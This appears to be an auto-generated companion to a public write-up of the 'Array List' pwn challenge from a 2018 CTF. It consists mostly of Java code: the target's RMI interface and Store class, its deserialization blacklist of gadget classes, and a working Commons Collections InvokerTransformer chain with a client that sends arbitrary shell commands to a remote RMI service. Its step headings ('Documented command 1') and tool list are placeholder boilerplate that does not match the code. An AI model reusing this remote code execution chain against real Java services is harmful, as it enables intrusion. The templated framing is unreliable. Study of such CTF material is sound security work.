# Array List (Pwn, 350p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BD4ECB610A972216`
> Repository: p4-team/ctf
> Original path: 2018-03-18-backdoor-ctf/pwn_array/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-03-18-backdoor-ctf/pwn_array/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018 03 18 Backdoor CTF
**Difficulty:** 

## Description

Public 2018 03 18 backdoor ctf write-up for Array List (Pwn, 350p).

## Concept

Public 2018 03 18 backdoor ctf write-up for Array List (Pwn, 350p).

## Objective

Reproduce the documented solution for Array List (Pwn, 350p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
public interface Service extends Remote {
    Store getStore() throws RemoteException;

    Store createArrayList(Store var1) throws RemoteException;

    Store createFastArrayList(Store var1) throws RemoteException;

    String getString(Store var1, int var2) throws RemoteException;

    Store addRandom(Store var1, int var2) throws RemoteException;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
import java.io.Serializable;
import java.util.ArrayList;
import java.util.Collection;
import org.apache.commons.collections.FastArrayList;

public class Store implements Serializable {
    private static final long serialVersionUID = -878586296715953149L;
    public Collection[] collections = new Collection[10];
    public int counter = 0;
    private static final int MAX_COLLECTIONS = 10;

    public Store() {
    }

    public int createArrayList() {
        if (this.counter == 10) {
            return 0;
        } else {
            ArrayList list = new ArrayList();
            this.collections[this.counter++] = list;
            return 1;
        }
    }

    public int createFastArrayList() {
        if (this.counter == 10) {
            return 0;
        } else {
            FastArrayList list = new FastArrayList();
            this.collections[this.counter++] = list;
            return 1;
        }
    }

    public int insert(int index, Object obj) {
        if (index >= 0 && index < 10) {
            if (this.collections[index] == null) {
                return 0;
            } else {
                this.collections[index].add(obj);
                return 1;
            }
        } else {
            return 0;
        }
    }
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```java
this.blacklist.add(this.internalName("java.lang.reflect.InvocationHandler"));
        this.blacklist.add(this.internalName("org.apache.commons.beanutils.BeanComparator"));
        this.blacklist.add(this.internalName("org.apache.commons.collections.map.LazyMap"));
        this.blacklist.add(this.internalName("org.apache.commons.collections4.comparators.TransformingComparator"));
        this.blacklist.add(this.internalName("org.apache.commons.collections4.functors.InstantiateTransformer"));
        this.blacklist.add(this.internalName("org.apache.commons.collections.keyvalue.TiedMapEntry"));
        this.blacklist.add(this.internalName("org.apache.commons.fileupload.disk.DiskFileItem"));
        this.blacklist.add(this.internalName("org.apache.commons.io.output.DeferredFileOutputStream"));
        this.blacklist.add(this.internalName("org.hibernate.tuple.component.AbstractComponentTuplizer"));
        this.blacklist.add(this.internalName("com.sun.rowset.JdbcRowSetImpl"));
        this.blacklist.add(this.internalName("org.jboss.interceptor.proxy.InterceptorMethodHandler"));
        this.blacklist.add(this.internalName("sun.rmi.transport.tcp.TCPEndpoint"));
        this.blacklist.add(this.internalName("sun.rmi.server.ActivationGroupImpl"));
        this.blacklist.add(this.internalName("javax.xml.transform.Templates"));
        this.blacklist.add(this.internalName("java.lang.reflect.Modifier"));
        this.blacklist.add(this.internalName("java.net.URLConnection"));
        this.blacklist.add(this.internalName("org.apache.commons.collections.functors.InstantiateTransformer"));
        this.blacklist.add(this.internalName("org.apache.commons.collections4.functors.InstantiateTransformer"));
        this.blacklist.add(this.internalName("org.codehaus.groovy.runtime.ConvertedClosure"));
        this.blacklist.add(this.internalName("org.codehaus.groovy.runtime.MethodClosure"));
        this.blacklist.add(this.internalName("org.springframework.beans.factory.ObjectFactory"));
        this.blacklist.add(this.internalName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl"));
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```java
public static Store preparePayload(final String command) {
	final Transformer[] transformers = new Transformer[]{
			new ConstantTransformer(Runtime.class),
			new InvokerTransformer("getMethod", new Class[]{
					String.class, Class[].class}, new Object[]{
					"getRuntime", new Class[0]}),
			new InvokerTransformer("invoke", new Class[]{
					Object.class, Object[].class}, new Object[]{
					null, new Object[0]}),
			new InvokerTransformer("exec",
					new Class[]{String.class}, new String[]{command}),
			new ConstantTransformer(1)};
	final Transformer transformerChain = new ChainedTransformer(transformers);
	Set backingSet = new HashSet<>();
	Set transformedSet = TransformedSet.decorate(backingSet, transformerChain);
	Store store = new Store();
	store.collections[0] = transformedSet;
	return store;
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```java
public static void main(final String[] args) throws Exception {
	System.setProperty("org.apache.commons.collections.enableUnsafeSerialization", "true");
	Registry registry = LocateRegistry.getRegistry(InetAddress.getByName("arraylist.dhavalkapil.com").getHostName(), 9999);
	Service service = (Service) registry.lookup("backdoor");
	Scanner sc = new Scanner(System.in);
	while (true) {
		System.out.print("> ");
		execCommand(service, sc.nextLine());
	}
}

private static void execCommand(Service service, String command) {
	try {
		service.addRandom(preparePayload(command), 0);
	} catch (Exception e) {
		e.printStackTrace();
	}
}
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-03-18-backdoor-ctf/pwn_array/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-03-18-backdoor-ctf/pwn_array/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
